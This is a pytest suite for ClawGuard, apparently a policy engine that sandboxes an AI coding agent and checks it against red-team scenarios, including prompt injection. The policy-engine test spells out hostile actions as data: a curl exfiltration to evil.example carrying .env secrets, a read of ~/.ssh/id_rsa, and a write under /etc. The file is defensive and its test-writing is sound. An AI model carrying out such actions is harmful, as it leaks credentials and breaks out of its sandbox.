"""End-to-end verification tests for ClawGuard (OpenClaw + NVIDIA OpenShell)."""

from __future__ import annotations

import json
import subprocess
import sys
from pathlib import Path

import pytest
import yaml
from fastapi.testclient import TestClient

ROOT = Path(__file__).resolve().parents[1]
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

from app import app  # noqa: E402
from clawguard.policy_engine import evaluate_action, load_policy_with_raw  # noqa: E402
from clawguard.runner import run_scenario  # noqa: E402
from clawguard.scenarios import list_scenarios  # noqa: E402

EXPECTED_SCENARIOS = [
    "untrusted_pr_ci_fix",
    "cve_dependency_patch",
    "red_team_prompt_injection",
]


def _parse_frontmatter(markdown_path: Path) -> dict:
    raw = markdown_path.read_text(encoding="utf-8")
    assert raw.startswith("---"), f"{markdown_path} must start with YAML frontmatter"
    parts = raw.split("---", 2)
    assert len(parts) >= 3, f"{markdown_path} is missing closing frontmatter delimiter"
    parsed = yaml.safe_load(parts[1])
    assert isinstance(parsed, dict)
    return parsed


def test_openshell_policy_yaml_valid_v1() -> None:
    policy_path = ROOT / "policies" / "clawguard-strict.yaml"
    assert policy_path.exists(), "policies/clawguard-strict.yaml must exist"

    loaded = load_policy_with_raw(policy_path)
    policy = loaded["parsed"]

    assert policy["version"] == 1
    assert "filesystem_policy" in policy
    fs = policy["filesystem_policy"]
    assert fs.get("include_workdir") is True
    assert "/sandbox" in fs.get("read_write", [])
    assert policy.get("landlock", {}).get("compatibility") == "best_effort"
    assert policy.get("process", {}).get("run_as_user") == "sandbox"
    assert policy.get("process", {}).get("run_as_group") == "sandbox"

    net = policy.get("network_policies", {})
    assert len(net) >= 1, "At least one deny-by-default network policy is required"
    for name, rule_set in net.items():
        assert rule_set.get("binaries"), f"network_policies.{name} must bind binaries"
        endpoints = rule_set.get("endpoints", [])
        assert endpoints, f"network_policies.{name} must declare endpoints"
        for ep in endpoints:
            assert ep.get("protocol") == "rest"
            assert ep.get("tls") == "terminate"
            assert ep.get("enforcement") == "enforce"

    assert policy.get("network_middlewares"), "network_middlewares should be configured"

    # Also verify the bundled policy_verifier.py CLI exits 0
    verifier = ROOT / "skill" / "clawguard" / "scripts" / "policy_verifier.py"
    proc = subprocess.run(
        [sys.executable, str(verifier), "--policy", str(policy_path)],
        capture_output=True,
        text=True,
        check=False,
    )
    assert proc.returncode == 0, f"policy_verifier.py failed: {proc.stderr or proc.stdout}"


def test_skill_frontmatter_and_plugin_manifest_valid() -> None:
    skill_md = ROOT / "skill" / "clawguard" / "SKILL.md"
    assert skill_md.exists()
    fm = _parse_frontmatter(skill_md)

    assert fm["name"] == "clawguard"
    assert isinstance(fm["description"], str) and len(fm["description"]) > 10
    assert fm["version"] == "1.0.0"
    requires = fm["metadata"]["openclaw"]["requires"]
    assert "python3" in requires["bins"]
    assert "openshell" in requires["bins"]
    assert isinstance(requires["env"], list)

    plugin_manifest_path = ROOT / "plugin" / "openclaw.plugin.json"
    assert plugin_manifest_path.exists()
    manifest = json.loads(plugin_manifest_path.read_text(encoding="utf-8"))
    assert manifest["id"] == "clawguard"
    assert manifest["entry"] == "index.ts"
    assert "configSchema" in manifest
    assert "policyPath" in manifest["configSchema"]["properties"]

    openclaw_cfg_path = ROOT / "openclaw.json"
    assert openclaw_cfg_path.exists()
    cfg = json.loads(openclaw_cfg_path.read_text(encoding="utf-8"))
    assert isinstance(cfg, dict)


def test_policy_engine_allows_sandbox_and_blocks_red_team_actions() -> None:
    allow_rw = evaluate_action("file_write", "/sandbox/demo_repo/app.py", binary="/usr/bin/python3")
    assert allow_rw["decision"] == "ALLOW"

    block_env = evaluate_action(
        "network_egress",
        "https://evil.example/exfil?secret=.env",
        binary="/usr/bin/curl",
    )
    assert block_env["decision"] == "BLOCK"

    block_ssh = evaluate_action("file_read", "~/.ssh/id_rsa", binary="/usr/bin/cat")
    assert block_ssh["decision"] == "BLOCK"

    block_host_write = evaluate_action("file_write", "/etc/clawguard_pwned", binary="/usr/bin/python3")
    assert block_host_write["decision"] == "BLOCK"


@pytest.mark.parametrize("scenario_id", EXPECTED_SCENARIOS)
def test_all_scenarios_block_three_attacks_and_remediate(scenario_id: str) -> None:
    result = run_scenario(scenario_id)
    assert result["scenario_id"] == scenario_id
    assert result["metrics"]["attacks_total"] == 3
    assert result["metrics"]["attacks_blocked"] == 3

    events = result["security_events"]
    assert len(events) == 3
    assert all(ev["decision"] == "BLOCK" for ev in events)

    # Confirm all three red-team attack classes are represented
    combined = " ".join(f"{ev['probe']} {ev['target']}" for ev in events).lower()
    assert ".env" in combined
    assert "ssh" in combined
    assert "/etc" in combined or "host" in combined

    # Confirm CI / CVE remediation succeeded
    assert result["ci_after"]["status"].upper() == "PASS"
    assert result["ci_after"]["failed"] == 0
    if scenario_id == "untrusted_pr_ci_fix":
        assert result["metrics"]["tests_fixed"] >= 1
    elif scenario_id == "cve_dependency_patch":
        assert result["metrics"]["cves_patched"] >= 1


def test_fastapi_endpoints_return_200_ok() -> None:
    client = TestClient(app)

    root_resp = client.get("/")
    assert root_resp.status_code == 200
    assert "ClawGuard" in root_resp.text

    health = client.get("/api/health")
    assert health.status_code == 200
    health_data = health.json()
    assert health_data["status"] == "ok"
    assert health_data["policy_version"] == 1

    scenarios_resp = client.get("/api/scenarios")
    assert scenarios_resp.status_code == 200
    scenarios = scenarios_resp.json()
    assert [s["scenario_id"] for s in scenarios] == EXPECTED_SCENARIOS

    policy_resp = client.get("/api/policy")
    assert policy_resp.status_code == 200
    policy_data = policy_resp.json()
    assert policy_data["version"] == 1
    assert "filesystem_policy" in policy_data["parsed"]
    assert "version: 1" in policy_data["raw_yaml"]

    for scenario_id in EXPECTED_SCENARIOS:
        run_resp = client.post("/api/run", json={"scenario_id": scenario_id})
        assert run_resp.status_code == 200
        run_data = run_resp.json()
        assert run_data["scenario_id"] == scenario_id
        assert run_data["metrics"]["attacks_blocked"] == 3
        assert run_data["metrics"]["attacks_total"] == 3

    bad_resp = client.post("/api/run", json={"scenario_id": "nonexistent_scenario"})
    assert bad_resp.status_code == 400
